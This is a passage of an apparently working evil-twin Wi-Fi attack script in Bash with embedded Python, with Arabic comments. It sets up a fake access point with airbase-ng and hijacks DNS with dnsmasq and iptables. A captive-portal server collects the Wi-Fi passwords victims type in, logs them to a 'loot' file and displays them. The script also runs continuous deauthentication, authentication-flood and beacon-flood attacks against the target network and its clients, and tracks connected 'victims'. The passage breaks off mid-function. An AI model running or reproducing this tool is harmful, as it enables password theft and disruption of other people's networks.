    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/en1.html
    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/en2.html
    echo "$PROFESSIONAL_PAGE" > /tmp/ghost_twin_www/en3.html

    # صفحة نجاح (تبقى كما هي)
    cat > /tmp/ghost_twin_www/success.html << 'EOF'
<!DOCTYPE html>
<html>
<head><title>Success</title>
<style>
    body { font-family: Arial; text-align: center; padding: 50px; background: linear-gradient(145deg, #0d47a1, #1976d2); color: white; }
    .container { background: rgba(255,255,255,0.1); padding: 40px; border-radius: 20px; max-width: 500px; margin: 0 auto; }
    h1 { font-size: 32px; } p { font-size: 18px; }
</style>
</head>
<body>
<div class="container">
    <h1>✓ Operation Completed</h1>
    <p>Your device has been successfully updated. You may now use the internet.</p>
</div>
</body>
</html>
EOF
}

# =============================================================================
# WEB SERVER (محسّن للسرعة)
# =============================================================================

start_web_server() {
    log "INFO" "تشغيل خادم HTTPS على المنفذ 443 مع شهادة SSL (وضع الأداء العالي)"
    
    create_captive_pages
    local cert_file=$(generate_ssl_cert)
    local page_file="/tmp/ghost_twin_www/${PAGE_LANG}${PAGE_NUMBER}.html"
    
    if [[ ! -f "$page_file" ]]; then
        page_file="/tmp/ghost_twin_www/ar1.html"
    fi
    
    fuser -k 80/tcp 443/tcp 2>/dev/null
    sleep 1
    
    cat > /tmp/ghost_twin_server.py << 'EOF'
#!/usr/bin/env python3
import http.server
import socketserver
import ssl
import urllib.parse
import json
import os
import sys
import threading
from datetime import datetime
import socket
import traceback

PORT_HTTP = 80
PORT_HTTPS = 443
LOOT_FILE = "/var/log/ghost_twin/ghost_twin_loot.log"
TARGET_ESSID = os.environ.get('TARGET_ESSID', 'Network')
PAGE_FILE = os.environ.get('PAGE_FILE', '/tmp/ghost_twin_www/ar1.html')
CERT_FILE = os.environ.get('CERT_FILE', '/etc/ghost_twin/certs/combined.pem')
THREADS = int(os.environ.get('HTTP_THREADS', '3'))

# إعدادات تحسين الأداء
TIMEOUT = 5
BUFFER_SIZE = 8192

class Handler(http.server.SimpleHTTPRequestHandler):
    timeout = TIMEOUT
    
    def log_message(self, format, *args):
        pass
    
    def handle_one_request(self):
        try:
            super().handle_one_request()
        except (ssl.SSLError, ConnectionResetError, BrokenPipeError, socket.error):
            pass
        except Exception:
            pass
    
    def do_GET(self):
        # مسارات الكشف عن البوابة المقيدة
        if self.path in ['/generate_204', '/hotspot-detect.html', '/connecttest.txt', '/ncsi.txt']:
            self.send_response(204 if self.path == '/generate_204' else 200)
            self.end_headers()
            return
        elif self.path.startswith('/library/test/success.html'):
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(b'<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>')
            return
        elif self.path == '/success':
            self.send_response(200)
            self.send_header('Content-type', 'text/html; charset=utf-8')
            self.end_headers()
            with open('/tmp/ghost_twin_www/success.html', 'rb') as f:
                self.wfile.write(f.read())
            return
        
        # الصفحة الرئيسية
        self.send_response(200)
        self.send_header('Content-type', 'text/html; charset=utf-8')
        self.send_header('Cache-Control', 'no-cache, no-store, must-revalidate')
        self.send_header('Pragma', 'no-cache')
        self.send_header('Expires', '0')
        self.send_header('Captive-Portal', 'true')
        self.end_headers()
        try:
            with open(PAGE_FILE, 'rb') as f:
                content = f.read().replace(b'__NETWORK_NAME__', TARGET_ESSID.encode('utf-8'))
                self.wfile.write(content)
        except Exception:
            self.wfile.write(b"<html><body><h1>Network Authentication Required</h1></body></html>")
    
    def do_POST(self):
        if self.path == '/submit':
            length = int(self.headers['Content-Length'])
            data = self.rfile.read(length).decode('utf-8')
            params = urllib.parse.parse_qs(data)
            password = params.get('password', [''])[0]
            
            log_entry = {
                'time': str(datetime.now()),
                'ssid': TARGET_ESSID,
                'password': password,
                'ip': self.client_address[0]
            }
            
            with open(LOOT_FILE, 'a', encoding='utf-8') as f:
                f.write(json.dumps(log_entry, ensure_ascii=False) + '\n')
            
            # طباعة في المحطة الطرفية
            print(f"\n{'='*50}")
            print(f"🔑 كلمة المرور: {password}")
            print(f"📱 IP: {self.client_address[0]}")
            print(f"🕒 الوقت: {datetime.now().strftime('%H:%M:%S')}")
            print(f"{'='*50}\n")
            
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'OK')
        else:
            self.send_response(404)
            self.end_headers()

# خادم متعدد الخيوط مع إعادة استخدام العنوان
class ThreadingHTTPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True
    request_queue_size = 100

# تشغيل خادم HTTP
httpd = ThreadingHTTPServer(("", PORT_HTTP), Handler)
print(f"[*] HTTP server running on port {PORT_HTTP} with threading")

# تشغيل خادم HTTPS إذا كانت الشهادة موجودة
try:
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(certfile=CERT_FILE)
    context.options |= ssl.OP_NO_TLSv1 | ssl.OP_NO_TLSv1_1  # استخدام TLS 1.2+
    context.options |= ssl.OP_IGNORE_UNEXPECTED_EOF
    
    httpd_https = ThreadingHTTPServer(("", PORT_HTTPS), Handler)
    httpd_https.socket = context.wrap_socket(httpd_https.socket, server_side=True)
    print(f"[*] HTTPS server running on port {PORT_HTTPS} with threading")
    
    # تشغيل كلا الخادمين في خيوط منفصلة
    def run_http():
        try:
            httpd.serve_forever()
        except Exception:
            pass
    
    def run_https():
        try:
            httpd_https.serve_forever()
        except Exception:
            pass
    
    t = threading.Thread(target=run_http)
    t.daemon = True
    t.start()
    
    t2 = threading.Thread(target=run_https)
    t2.daemon = True
    t2.start()
    
    # البقاء قيد التشغيل
    while True:
        threading.Event().wait(1)
except Exception as e:
    print(f"[!] HTTPS error: {e}, falling back to HTTP only")
    httpd.serve_forever()
EOF

    export TARGET_ESSID="${TARGET_ESSID}"
    export PAGE_FILE="${page_file}"
    export CERT_FILE="${cert_file}"
    export HTTP_THREADS="${HTTP_THREADS}"
    
    python3 /tmp/ghost_twin_server.py > /tmp/ghost_twin_web.log 2>&1 &
    WEB_SERVER_PID=$!
    BACKGROUND_PIDS+=($WEB_SERVER_PID)
    WEB_RESTART_COUNT=0
    sleep 3
    log "SUCCESS" "خادم HTTPS جاهز على المنفذ 443 (HTTPS مع شهادة صالحة) - وضع متعدد الخيوط PID $WEB_SERVER_PID"
}

# =============================================================================
# وظائف تشغيل المكونات
# =============================================================================

# ---------- Airbase-ng مع محاولات متعددة ----------
try_airbase_options() {
    local option_set=$1
    local airbase_cmd=""
    
    case $option_set in
        1) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        2) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" -P "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        3) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" -Y "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        4) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" -P -Y "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        5) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" -v 1 "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        6) airbase-ng -e "${TARGET_ESSID}" -c "${TARGET_CHANNEL}" -P -Y -v 1 "${MONITOR_INTERFACE}" >/dev/null 2>&1 & ;;
        *) return 1 ;;
    esac
    
    local pid=$!
    sleep 4
    if kill -0 $pid 2>/dev/null; then
        echo $pid
        return 0
    else
        return 1
    fi
}

start_airbase_with_retry() {
    log "INFO" "محاولة تشغيل airbase-ng بعدة خيارات توافق..."
    
    local success=false
    local selected_pid=""
    
    for attempt in $(seq 1 $AIRBASE_RETRY_COUNT); do
        log "INFO" "محاولة $attempt من $AIRBASE_RETRY_COUNT..."
        
        pkill airbase-ng
        sleep 2
        
        iwconfig "${MONITOR_INTERFACE}" channel "${TARGET_CHANNEL}"
        
        for opt_set in 1 2 3 4 5 6; do
            log "INFO" "تجربة مجموعة الخيارات $opt_set..."
            local pid=$(try_airbase_options $opt_set)
            if [[ -n "$pid" ]]; then
                success=true
                selected_pid=$pid
                log "SUCCESS" "تم تشغيل airbase-ng بنجاح باستخدام مجموعة الخيارات $opt_set"
                break 2
            fi
        done
        
        if [[ "$success" == false ]]; then
            log "WARNING" "فشلت المحاولة $attempt، إعادة المحاولة بعد 3 ثوانٍ..."
            sleep 3
        fi
    done
    
    if [[ "$success" == true ]]; then
        AIRBASE_PID=$selected_pid
        BACKGROUND_PIDS+=($AIRBASE_PID)
        AIRBASE_RESTART_COUNT=0
        log "SUCCESS" "airbase-ng يعمل (شبكة مفتوحة) مع PID $AIRBASE_PID"
        
        # إعداد واجهة at0
        ifconfig at0 up
        ifconfig at0 192.168.1.1 netmask 255.255.255.0
        sleep 3
        
        # التأكد من أن at0 ظهرت
        local at0_attempts=0
        while ! ifconfig at0 >/dev/null 2>&1; do
            if [[ $at0_attempts -ge 5 ]]; then
                log "ERROR" "فشل إنشاء واجهة at0 بعد 5 محاولات"
                return 1
            fi
            log "WARNING" "في انتظار ظهور at0... (${at0_attempts}/5)"
            sleep 2
            ((at0_attempts++))
        done
        
        log "SUCCESS" "واجهة at0 جاهزة"
        return 0
    else
        log "ERROR" "فشل تشغيل airbase-ng بعد $AIRBASE_RETRY_COUNT محاولات"
        return 1
    fi
}

start_airbase() {
    start_airbase_with_retry
}

# ---------- DNSMASQ ----------
start_dnsmasq() {
    log "INFO" "تشغيل DHCP/DNS على at0 مع دعم RFC8910"
    
    pkill dnsmasq
    sleep 2
    
    # التحقق من وجود at0
    if ! ifconfig at0 >/dev/null 2>&1; then
        log "ERROR" "الواجهة at0 غير موجودة"
        return 1
    fi
    
    local dnsmasq_conf="/tmp/ghost_twin_dnsmasq.conf"
    cat > "$dnsmasq_conf" << EOF
interface=at0
dhcp-range=192.168.1.10,192.168.1.100,255.255.255.0,12h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
dhcp-leasefile=${DHCP_LEASE_FILE}
log-facility=/dev/null
dhcp-option=114,https://captive.portal.local/
address=/#/192.168.1.1
address=/captive.apple.com/192.168.1.1
address=/gsp1.apple.com/192.168.1.1
address=/www.apple.com/192.168.1.1
address=/connectivitycheck.gstatic.com/192.168.1.1
address=/www.gstatic.com/192.168.1.1
address=/www.msftconnecttest.com/192.168.1.1
address=/www.msftncsi.com/192.168.1.1
address=/nmcheck.gnome.org/192.168.1.1
address=/clients3.google.com/192.168.1.1
address=/edge.microsoft.com/192.168.1.1
address=/www.google.com/192.168.1.1
no-resolv
bind-interfaces
EOF

    if ! dnsmasq --test -C "$dnsmasq_conf" >/dev/null 2>&1; then
        log "ERROR" "خطأ في إعدادات dnsmasq"
        return 1
    fi
    
    dnsmasq -C "$dnsmasq_conf" --no-daemon >/dev/null 2>&1 &
    DNSMASQ_PID=$!
    sleep 2
    
    if kill -0 $DNSMASQ_PID 2>/dev/null; then
        BACKGROUND_PIDS+=($DNSMASQ_PID)
        DNSMASQ_RESTART_COUNT=0
        log "SUCCESS" "DHCP/DNS جاهز (مع DHCP Option 114) PID $DNSMASQ_PID"
        return 0
    else
        log "ERROR" "فشل تشغيل dnsmasq"
        return 1
    fi
}

# ---------- IPTABLES ----------
setup_iptables() {
    log "INFO" "إعداد قواعد التوجيه (HTTP إلى 80، HTTPS إلى 443)"
    
    echo 1 > /proc/sys/net/ipv4/ip_forward
    
    iptables --flush
    iptables -t nat --flush
    
    iptables -t nat -A PREROUTING -i at0 -p tcp --dport 80 -j REDIRECT --to-port 80
    iptables -t nat -A PREROUTING -i at0 -p tcp --dport 443 -j REDIRECT --to-port 443
    
    iptables -A INPUT -i at0 -p tcp --dport 80 -j ACCEPT
    iptables -A INPUT -i at0 -p tcp --dport 443 -j ACCEPT
    
    log "SUCCESS" "تم ضبط التوجيه (المنفذان 80 و 443)"
}

# ---------- DEAUTH ENGINE محسّن (4 طرق) مع نوافذ XTerm ----------
start_deauth() {
    log "INFO" "بدء هجوم قطع الاتصال بقوة ${DEAUTH_INTENSITY}"
    
    iwconfig "${MONITOR_INTERFACE}" channel "${TARGET_CHANNEL}"
    
    DEAUTH_LOG1="/tmp/ghost_twin_deauth1.log"
    DEAUTH_LOG2="/tmp/ghost_twin_deauth2.log"
    DEAUTH_LOG3="/tmp/ghost_twin_deauth3.log"
    DEAUTH_LOG4="/tmp/ghost_twin_deauth4.log"
    
    # تنظيف أي عمليات سابقة
    pkill -f "aireplay-ng.*${TARGET_BSSID}"
    pkill -f "mdk4.*${TARGET_BSSID}"
    sleep 1
    
    # Method 1: aireplay-ng broadcast deauth (زيادة timeout إلى 2 ثانية لتقليل الحمل)
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            echo "[$(date +%H:%M:%S)] Method 1: aireplay-ng broadcast deauth" >> "$DEAUTH_LOG1"
            timeout 2 aireplay-ng -0 10 -a "${TARGET_BSSID}" -D "${MONITOR_INTERFACE}" --ignore-negative-one >> "$DEAUTH_LOG1" 2>&1
            sleep 0.5
        done
    } &
    local pid1=$!
    DEAUTH_PIDS+=($pid1)
    BACKGROUND_PIDS+=($pid1)
    
    # Method 2: mdk4 broadcast deauth (mode d)
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            echo "[$(date +%H:%M:%S)] Method 2: mdk4 broadcast deauth" >> "$DEAUTH_LOG2"
            timeout 2 mdk4 "${MONITOR_INTERFACE}" d -B "${TARGET_BSSID}" -c "${TARGET_CHANNEL}" -s $DEAUTH_INTENSITY >> "$DEAUTH_LOG2" 2>&1
            sleep 0.5
        done
    } &
    local pid2=$!
    DEAUTH_PIDS+=($pid2)
    BACKGROUND_PIDS+=($pid2)
    
    # Method 3: mdk4 authentication flood (mode a)
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            echo "[$(date +%H:%M:%S)] Method 3: mdk4 auth flood" >> "$DEAUTH_LOG3"
            timeout 2 mdk4 "${MONITOR_INTERFACE}" a -a "${TARGET_BSSID}" -s $((DEAUTH_INTENSITY/2)) >> "$DEAUTH_LOG3" 2>&1
            sleep 0.5
        done
    } &
    local pid3=$!
    DEAUTH_PIDS+=($pid3)
    BACKGROUND_PIDS+=($pid3)
    
    # Method 4: mdk4 beacon flood (mode b) لتشويش العملاء
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            echo "[$(date +%H:%M:%S)] Method 4: mdk4 beacon flood" >> "$DEAUTH_LOG4"
            timeout 2 mdk4 "${MONITOR_INTERFACE}" b -a "${TARGET_BSSID}" -c "${TARGET_CHANNEL}" -s $((DEAUTH_INTENSITY/3)) >> "$DEAUTH_LOG4" 2>&1
            sleep 0.5
        done
    } &
    local pid4=$!
    DEAUTH_PIDS+=($pid4)
    BACKGROUND_PIDS+=($pid4)
    
    # Targeted deauth ضد العملاء المكتشفين (باستخدام الواجهة المزدوجة إن وجدت)
    {
        local client_file="/tmp/ghost_twin_clients.csv"
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            local monitor_iface="${MONITOR_INTERFACE}"
            if [[ "$USE_DUAL_INTERFACE" == true && -n "$SECOND_MONITOR_INTERFACE" ]]; then
                monitor_iface="$SECOND_MONITOR_INTERFACE"
            fi
            timeout 10 airodump-ng "${monitor_iface}" --bssid "${TARGET_BSSID}" -c "${TARGET_CHANNEL}" -w /tmp/ghost_twin_clients --output-format csv --background 1 >/dev/null 2>&1
            if [[ -f "${client_file}-01.csv" ]]; then
                grep -E '([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}' "${client_file}-01.csv" | while read -r line; do
                    client_mac=$(echo "$line" | awk -F, '{print $1}' | tr -d ' ')
                    if [[ -n "$client_mac" && "$client_mac" != "${TARGET_BSSID}" ]]; then
                        timeout 1 aireplay-ng -0 2 -a "${TARGET_BSSID}" -c "$client_mac" -D "${MONITOR_INTERFACE}" --ignore-negative-one >/dev/null 2>&1
                        sleep 0.1
                    fi
                done
            fi
            rm -f /tmp/ghost_twin_clients* 2>/dev/null
            sleep 2
        done
    } &
    BACKGROUND_PIDS+=($!)
    
    # فتح نوافذ xterm لعرض سجلات كل طريقة
    xterm -geometry 100x20 -title "Deauth Method 1: aireplay-ng" -e "tail -f $DEAUTH_LOG1" &
    XTERM_DEAUTH1_PID=$!
    
    xterm -geometry 100x20 -title "Deauth Method 2: mdk4 broadcast" -e "tail -f $DEAUTH_LOG2" &
    XTERM_DEAUTH2_PID=$!
    
    xterm -geometry 100x20 -title "Deauth Method 3: mdk4 auth flood" -e "tail -f $DEAUTH_LOG3" &
    XTERM_DEAUTH3_PID=$!
    
    xterm -geometry 100x20 -title "Deauth Method 4: mdk4 beacon flood" -e "tail -f $DEAUTH_LOG4" &
    XTERM_DEAUTH4_PID=$!
    
    log "SUCCESS" "هجوم قطع الاتصال نشط (4 طرق + استهداف العملاء)"
}

# =============================================================================
# دوال المراقبة (airbase, dnsmasq, web, at0, iptables, deauth)
# =============================================================================

monitor_airbase() {
    log "INFO" "بدء مراقبة استقرار الشبكة الوهمية (كل ${AIRBASE_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $AIRBASE_CHECK_INTERVAL
            if ! kill -0 $AIRBASE_PID 2>/dev/null; then
                ((AIRBASE_RESTART_COUNT++))
                log "WARNING" "airbase-ng توقف! إعادة التشغيل (محاولة #${AIRBASE_RESTART_COUNT})..."
                start_airbase_with_retry
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

monitor_dnsmasq() {
    log "INFO" "بدء مراقبة استقرار DNS/DHCP (كل ${DNSMASQ_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $DNSMASQ_CHECK_INTERVAL
            if ! kill -0 $DNSMASQ_PID 2>/dev/null; then
                ((DNSMASQ_RESTART_COUNT++))
                log "WARNING" "dnsmasq توقف! إعادة التشغيل (محاولة #${DNSMASQ_RESTART_COUNT})..."
                pkill dnsmasq
                sleep 2
                # تأكد من وجود at0 قبل إعادة التشغيل
                if ifconfig at0 >/dev/null 2>&1; then
                    dnsmasq -C /tmp/ghost_twin_dnsmasq.conf --no-daemon >/dev/null 2>&1 &
                    DNSMASQ_PID=$!
                    sleep 2
                    if kill -0 $DNSMASQ_PID 2>/dev/null; then
                        log "SUCCESS" "تم إعادة تشغيل dnsmasq بنجاح"
                    else
                        log "ERROR" "فشل إعادة تشغيل dnsmasq"
                    fi
                else
                    log "ERROR" "الواجهة at0 غير موجودة، لا يمكن إعادة تشغيل dnsmasq"
                fi
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

monitor_web_server() {
    log "INFO" "بدء مراقبة خادم الويب (كل ${WEB_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $WEB_CHECK_INTERVAL
            if ! kill -0 $WEB_SERVER_PID 2>/dev/null; then
                ((WEB_RESTART_COUNT++))
                log "WARNING" "خادم الويب توقف! إعادة التشغيل (محاولة #${WEB_RESTART_COUNT})..."
                local cert_file=$(generate_ssl_cert)
                local page_file="/tmp/ghost_twin_www/${PAGE_LANG}${PAGE_NUMBER}.html"
                export TARGET_ESSID="${TARGET_ESSID}"
                export PAGE_FILE="${page_file}"
                export CERT_FILE="${cert_file}"
                export HTTP_THREADS="${HTTP_THREADS}"
                python3 /tmp/ghost_twin_server.py > /tmp/ghost_twin_web.log 2>&1 &
                WEB_SERVER_PID=$!
                sleep 3
                if kill -0 $WEB_SERVER_PID 2>/dev/null; then
                    log "SUCCESS" "تم إعادة تشغيل خادم الويب بنجاح"
                else
                    log "ERROR" "فشل إعادة تشغيل خادم الويب"
                fi
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

monitor_at0_interface() {
    log "INFO" "بدء مراقبة واجهة at0 (كل ${AT0_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $AT0_CHECK_INTERVAL
            if ! ifconfig at0 >/dev/null 2>&1; then
                log "WARNING" "واجهة at0 غير موجودة، إعادة إنشائها..."
                # إذا كان airbase-ng لا يزال يعمل، فقد نحتاج فقط لإعادة رفع الواجهة
                if kill -0 $AIRBASE_PID 2>/dev/null; then
                    ifconfig at0 up 2>/dev/null
                    ifconfig at0 192.168.1.1 netmask 255.255.255.0 2>/dev/null
                    if ifconfig at0 >/dev/null 2>&1; then
                        log "SUCCESS" "تم إعادة إنشاء at0"
                        # إعادة تشغيل dnsmasq إذا لزم الأمر
                        if ! kill -0 $DNSMASQ_PID 2>/dev/null; then
                            log "WARNING" "dnsmasq غير عامل، إعادة تشغيله..."
                            start_dnsmasq
                        fi
                    else
                        log "ERROR" "فشل إعادة إنشاء at0، قد تحتاج إلى إعادة تشغيل airbase-ng"
                    fi
                else
                    log "ERROR" "airbase-ng غير عامل، لا يمكن إنشاء at0"
                fi
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

monitor_iptables() {
    log "INFO" "بدء مراقبة قواعد iptables (كل ${IPTABLES_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $IPTABLES_CHECK_INTERVAL
            if ! iptables -t nat -C PREROUTING -i at0 -p tcp --dport 80 -j REDIRECT --to-port 80 2>/dev/null; then
                log "WARNING" "قواعد iptables مفقودة، إعادة تطبيق..."
                iptables -t nat -A PREROUTING -i at0 -p tcp --dport 80 -j REDIRECT --to-port 80 2>/dev/null
                iptables -t nat -A PREROUTING -i at0 -p tcp --dport 443 -j REDIRECT --to-port 443 2>/dev/null
                iptables -A INPUT -i at0 -p tcp --dport 80 -j ACCEPT 2>/dev/null
                iptables -A INPUT -i at0 -p tcp --dport 443 -j ACCEPT 2>/dev/null
                echo 1 > /proc/sys/net/ipv4/ip_forward
                log "SUCCESS" "تم إعادة تطبيق iptables"
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

monitor_deauth() {
    log "INFO" "بدء مراقبة عمليات الهجوم (كل ${DEAUTH_CHECK_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $DEAUTH_CHECK_INTERVAL
            
            local any_dead=false
            for pid in "${DEAUTH_PIDS[@]}"; do
                if ! kill -0 $pid 2>/dev/null; then
                    any_dead=true
                    break
                fi
            done
            
            if [[ "$any_dead" == true ]]; then
                ((DEAUTH_RESTART_COUNT++))
                log "WARNING" "بعض عمليات الهجوم توقفت! إعادة التشغيل (محاولة #${DEAUTH_RESTART_COUNT})..."
                
                # قتل النوافذ القديمة
                kill $XTERM_DEAUTH1_PID $XTERM_DEAUTH2_PID $XTERM_DEAUTH3_PID $XTERM_DEAUTH4_PID 2>/dev/null
                
                for pid in "${DEAUTH_PIDS[@]}"; do
                    kill -TERM $pid 2>/dev/null
                done
                DEAUTH_PIDS=()
                
                iwconfig "${MONITOR_INTERFACE}" channel "${TARGET_CHANNEL}"
                
                # Method 1
                {
                    while [[ "${SCRIPT_RUNNING}" == true ]]; do
                        echo "[$(date +%H:%M:%S)] Method 1: aireplay-ng broadcast deauth" >> "$DEAUTH_LOG1"
                        timeout 2 aireplay-ng -0 10 -a "${TARGET_BSSID}" -D "${MONITOR_INTERFACE}" --ignore-negative-one >> "$DEAUTH_LOG1" 2>&1
                        sleep 0.5
                    done
                } &
                DEAUTH_PIDS+=($!)
                
                # Method 2
                {
                    while [[ "${SCRIPT_RUNNING}" == true ]]; do
                        echo "[$(date +%H:%M:%S)] Method 2: mdk4 broadcast deauth" >> "$DEAUTH_LOG2"
                        timeout 2 mdk4 "${MONITOR_INTERFACE}" d -B "${TARGET_BSSID}" -c "${TARGET_CHANNEL}" -s $DEAUTH_INTENSITY >> "$DEAUTH_LOG2" 2>&1
                        sleep 0.5
                    done
                } &
                DEAUTH_PIDS+=($!)
                
                # Method 3
                {
                    while [[ "${SCRIPT_RUNNING}" == true ]]; do
                        echo "[$(date +%H:%M:%S)] Method 3: mdk4 auth flood" >> "$DEAUTH_LOG3"
                        timeout 2 mdk4 "${MONITOR_INTERFACE}" a -a "${TARGET_BSSID}" -s $((DEAUTH_INTENSITY/2)) >> "$DEAUTH_LOG3" 2>&1
                        sleep 0.5
                    done
                } &
                DEAUTH_PIDS+=($!)
                
                # Method 4
                {
                    while [[ "${SCRIPT_RUNNING}" == true ]]; do
                        echo "[$(date +%H:%M:%S)] Method 4: mdk4 beacon flood" >> "$DEAUTH_LOG4"
                        timeout 2 mdk4 "${MONITOR_INTERFACE}" b -a "${TARGET_BSSID}" -c "${TARGET_CHANNEL}" -s $((DEAUTH_INTENSITY/3)) >> "$DEAUTH_LOG4" 2>&1
                        sleep 0.5
                    done
                } &
                DEAUTH_PIDS+=($!)
                
                # إعادة فتح النوافذ
                xterm -geometry 100x20 -title "Deauth Method 1: aireplay-ng" -e "tail -f $DEAUTH_LOG1" &
                XTERM_DEAUTH1_PID=$!
                xterm -geometry 100x20 -title "Deauth Method 2: mdk4 broadcast" -e "tail -f $DEAUTH_LOG2" &
                XTERM_DEAUTH2_PID=$!
                xterm -geometry 100x20 -title "Deauth Method 3: mdk4 auth flood" -e "tail -f $DEAUTH_LOG3" &
                XTERM_DEAUTH3_PID=$!
                xterm -geometry 100x20 -title "Deauth Method 4: mdk4 beacon flood" -e "tail -f $DEAUTH_LOG4" &
                XTERM_DEAUTH4_PID=$!
                
                log "SUCCESS" "تم إعادة تشغيل عمليات الهجوم والنوافذ"
            fi
        done
    } &
    BACKGROUND_PIDS+=($!)
}

# =============================================================================
# مراقبة الضحايا (مع تصحيح الخطأ الحسابي)
# =============================================================================

monitor_victims() {
    log "INFO" "بدء مراقبة الضحايا المتصلين"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            local count=0
            if [[ -f "${DHCP_LEASE_FILE}" ]]; then
                count=$(grep -c "^[0-9]" "${DHCP_LEASE_FILE}" 2>/dev/null | tr -d '[:space:]')
                [[ -z "$count" ]] && count=0
            fi
            
            if command -v arp-scan >/dev/null 2>&1; then
                local arp_count=$(arp-scan --interface=at0 --localnet --retry=1 2>/dev/null | grep -c "192.168.1." | tr -d '[:space:]' || echo 0)
                if [[ $arp_count -gt $count ]]; then
                    count=$arp_count
                fi
            fi
            
            # التأكد من أن count عدد صحيح
            count=$((count + 0))
            
            if [[ $count -ne $VICTIM_COUNT ]]; then
                VICTIM_COUNT=$count
                echo -e "\r${GREEN}👥 الضحايا المتصلون: ${BOLD}${VICTIM_COUNT}${NC}    \c"
            fi
            sleep 3
        done
    } &
    BACKGROUND_PIDS+=($!)
}

# =============================================================================
# نوافذ مراقبة إضافية (airodump)
# =============================================================================

monitor_clients_gui() {
    log "INFO" "فتح نافذة لمراقبة الهدف (الشبكة الوهمية)"
    
    xterm -geometry 110x30 -title "Target Monitoring (Fake AP): ${TARGET_ESSID}" -e "airodump-ng ${MONITOR_INTERFACE} --bssid ${TARGET_BSSID} -c ${TARGET_CHANNEL}" &
    XTERM_AIRDUMP_PID=$!
}

monitor_original_clients() {
    log "INFO" "فتح نافذة لمراقبة العملاء في الشبكة الأساسية"
    
    local monitor_iface="${MONITOR_INTERFACE}"
    if [[ "$USE_DUAL_INTERFACE" == true && -n "$SECOND_MONITOR_INTERFACE" ]]; then
        monitor_iface="$SECOND_MONITOR_INTERFACE"
    fi
    
    xterm -geometry 110x30 -title "Original Network Clients: ${TARGET_ESSID}" -e "airodump-ng ${monitor_iface} --bssid ${TARGET_BSSID} -c ${TARGET_CHANNEL}" &
    XTERM_MONITOR_PID=$!
}

# =============================================================================
# نافذة عرض كلمات المرور (loot)
# =============================================================================

start_loot_window() {
    log "INFO" "فتح نافذة عرض كلمات المرور"
    xterm -geometry 80x20 -title "Captured Passwords" -e "tail -f ${LOOT_FILE} | while read line; do clear; echo -e '\e[1;32m════════════════════════════════════\e[0m'; echo -e '\e[1;33m   كلمات المرور الملتقطة\e[0m'; echo -e '\e[1;32m════════════════════════════════════\e[0m'; echo \"\$line\" | python3 -m json.tool 2>/dev/null || echo \"\$line\"; done" &
    XTERM_LOOT_PID=$!
    BACKGROUND_PIDS+=($XTERM_LOOT_PID)
}

# =============================================================================
# دالة إعادة المسح وتحديث القناة مع نافذة مؤقتة
# =============================================================================

rescan_target_and_update_channel() {
    log "INFO" "إعادة مسح الشبكة المستهدفة لتحديث القناة..."
    
    local scan_file="/tmp/ghost_twin_rescan"
    local monitor_iface="${MONITOR_INTERFACE}"
    if [[ "$USE_DUAL_INTERFACE" == true && -n "$SECOND_MONITOR_INTERFACE" ]]; then
        monitor_iface="$SECOND_MONITOR_INTERFACE"
    fi
    
    # فتح نافذة مؤقتة للمسح
    xterm -geometry 110x30 -title "Rescanning Target: ${TARGET_ESSID}" -e "airodump-ng ${monitor_iface} --bssid ${TARGET_BSSID} -c ${TARGET_CHANNEL} --write ${scan_file} --output-format csv; sleep 3" &
    XTERM_RESCAN_PID=$!
    
    sleep 15  # انتظار المسح
    kill $XTERM_RESCAN_PID 2>/dev/null
    sleep 2
    
    if [[ -f "${scan_file}-01.csv" ]]; then
        local new_channel=$(grep "${TARGET_BSSID}" "${scan_file}-01.csv" 2>/dev/null | awk -F, '{print $4}' | tr -d ' ')
        if [[ -n "$new_channel" && "$new_channel" != "$TARGET_CHANNEL" ]]; then
            log "WARNING" "تغيرت قناة الهدف من ${TARGET_CHANNEL} إلى ${new_channel} - تحديث..."
            TARGET_CHANNEL="$new_channel"
        else
            log "INFO" "القناة لا تزال ${TARGET_CHANNEL}"
        fi
        rm -f "${scan_file}"*
    else
